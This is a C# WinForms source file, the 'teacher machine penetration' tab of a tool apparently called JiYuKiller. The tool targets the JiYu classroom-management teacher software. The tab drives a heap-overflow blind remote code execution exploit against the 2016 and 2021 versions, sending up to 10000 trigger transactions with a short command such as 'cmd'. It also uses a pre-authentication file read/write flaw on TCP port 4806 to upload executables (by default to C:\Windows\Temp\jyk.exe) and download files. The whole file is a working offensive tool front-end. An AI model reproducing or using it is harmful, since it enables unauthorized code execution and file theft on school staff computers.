// 第八页签：教师机渗透（2016 豪华版教师端堆溢出盲打 RCE + TCP4806 预认证文件读写）
using JiYuKiller.Core.JiYu;

namespace JiYuKiller.App;

public partial class MainForm
{
    private TextBox tvIp = null!, tvCmd = null!, tvTimes = null!, tvUpLocal = null!, tvUpRemote = null!, tvDnRemote = null!;
    private ComboBox tvYear = null!;
    private ProgressBar tvBar = null!;
    private CancellationTokenSource? _tvCts;

    private TabPage BuildTeacherVulnTab()
    {
        var tab = new TabPage("教师机渗透") { ToolTipText = "极域教师端 2016 堆溢出盲打 RCE（vtable 0x667310）+ 4806 预认证文件读写" };
        var p = new TableLayoutPanel { Dock = DockStyle.Fill, ColumnCount = 3, RowCount = 6, Padding = new Padding(8) };
        p.ColumnStyles.Add(new ColumnStyle(SizeType.Absolute, 90));
        p.ColumnStyles.Add(new ColumnStyle(SizeType.Percent, 100));
        p.ColumnStyles.Add(new ColumnStyle(SizeType.Absolute, 130));
        for (int i = 0; i < 6; i++) p.RowStyles.Add(new RowStyle(SizeType.Absolute, 36));

        int r = 0;
        p.Controls.Add(new Label { Text = "教师机 IP:", AutoSize = true }, 0, r);
        tvIp = new TextBox { Text = "192.168.1.254", Width = 180 }; p.Controls.Add(tvIp, 1, r);
        tvYear = new ComboBox { DropDownStyle = ComboBoxStyle.DropDownList, Width = 110 };
        tvYear.Items.AddRange(new object[] { "2016 豪华版 (4705)", "2021 版 (4988)" });
        tvYear.SelectedIndex = 0;
        p.Controls.Add(tvYear, 2, r); r++;

        p.Controls.Add(new Label { Text = "盲打命令:", AutoSize = true }, 0, r);
        // 盲打命令限 1-4 个 ASCII 字符（WinExec 直接取触发帧前 4 字节，如 cmd / note / calc）；概率命中，实测 150 事务命中约 60 个 cmd。
        tvCmd = new TextBox { Text = "cmd" }; p.Controls.Add(tvCmd, 1, r);
        tvTimes = new TextBox { Text = "150", Width = 60 }; p.Controls.Add(tvTimes, 2, r); r++;

        var btns = new FlowLayoutPanel { Dock = DockStyle.Fill };
        var runBtn = Btn("执行盲打 RCE", () => TvRun());
        var stopBtn = Btn("停止", () => { _tvCts?.Cancel(); });
        btns.Controls.Add(runBtn); btns.Controls.Add(stopBtn);
        p.Controls.Add(btns, 0, r);
        p.SetColumnSpan(btns, 2); r++;

        tvBar = new ProgressBar { Dock = DockStyle.Fill, Maximum = 100 };
        p.Controls.Add(tvBar, 0, r);
        p.SetColumnSpan(tvBar, 3); r++;

        p.Controls.Add(new Label { Text = "本地上传:", AutoSize = true }, 0, r);
        tvUpLocal = new TextBox { Text = "" }; p.Controls.Add(tvUpLocal, 1, r);
        var upBrowse = Btn("浏览...", () => { using var d = new OpenFileDialog(); if (d.ShowDialog() == DialogResult.OK) tvUpLocal.Text = d.FileName; });
        p.Controls.Add(upBrowse, 2, r); r++;

        p.Controls.Add(new Label { Text = "远端路径:", AutoSize = true }, 0, r);
        tvUpRemote = new TextBox { Text = "C:\\Windows\\Temp\\jyk.exe" }; p.Controls.Add(tvUpRemote, 1, r);
        var upBtn = Btn("上传到教师机", () => TvUpload()); p.Controls.Add(upBtn, 2, r); r++;

        var bottom = new FlowLayoutPanel { Dock = DockStyle.Fill };
        bottom.Controls.Add(new Label { Text = "下载文件(教师机路径):", AutoSize = true });
        tvDnRemote = new TextBox { Text = "C:\\Windows\\Temp\\test.txt", Width = 300 };
        bottom.Controls.Add(tvDnRemote);
        bottom.Controls.Add(Btn("下载到本地", () => TvDownload()));
        p.Controls.Add(bottom, 0, 5);
        p.SetColumnSpan(bottom, 3);

        tab.Controls.Add(p);
        return tab;
    }

    private async void TvRun()
    {
        var ip = tvIp.Text.Trim();
        if (!System.Net.IPAddress.TryParse(ip, out _)) { Log("[教师机] IP 无效"); return; }
        if (!int.TryParse(tvTimes.Text.Trim(), out var n) || n < 1 || n > 10000) { Log("[教师机] 事务数无效 (1-10000)"); return; }
        var cmd = tvCmd.Text.Trim();
        if (cmd.Length == 0) return;
        _tvCts?.Cancel();
        _tvCts = new CancellationTokenSource();
        var year = tvYear.SelectedIndex == 1 ? 2021 : 2016;
        var eng = new TeacherVulnEngine(ip) { TargetYear = year };
        tvBar.Value = 0;
        Log($"[教师机] 开始盲打: {ip} ({year} 版) 命令 \"{cmd}\" × {n} 事务");
        try
        {
            var stat = await eng.BlindExecAsync(cmd, n, _tvCts.Token,
                (done, total) => Ui(() => tvBar.Value = total == 0 ? 0 : (int)(done * 100L / total)));
            Log($"[教师机] {stat}");
            Ui(() => tvBar.Value = 100);
        }
        catch (OperationCanceledException) { Log("[教师机] 已停止"); }
        catch (Exception ex) { Log($"[教师机] 失败: {ex.Message}"); }
    }

    private async void TvUpload()
    {
        var ip = tvIp.Text.Trim();
        var local = tvUpLocal.Text.Trim();
        var remote = tvUpRemote.Text.Trim();
        if (local.Length == 0 || remote.Length == 0 || !File.Exists(local)) { Log("[教师机] 本地文件无效"); return; }
        Log($"[教师机] 上传 {local} → {ip}:{remote} ...");
        var (ok, err) = await MediaFs.UploadAsync(ip, local, remote);
        Log($"[教师机] {(ok ? "上传完成" : $"上传失败: {err}")}");
    }

    private async void TvDownload()
    {
        var ip = tvIp.Text.Trim();
        var remote = tvDnRemote.Text.Trim();
        if (remote.Length == 0) return;
        var local = Path.Combine("received", Path.GetFileName(remote));
        Directory.CreateDirectory("received");
        Log($"[教师机] 下载 {ip}:{remote} ...");
        var (ok, data, err) = await MediaFs.DownloadAsync(ip, remote);
        if (ok && data != null)
        {
            File.WriteAllBytes(local, data);
            Log($"[教师机] 下载完成 {data.Length} 字节 → {local}");
        }
        else Log($"[教师机] 下载失败: {err}");
    }
}
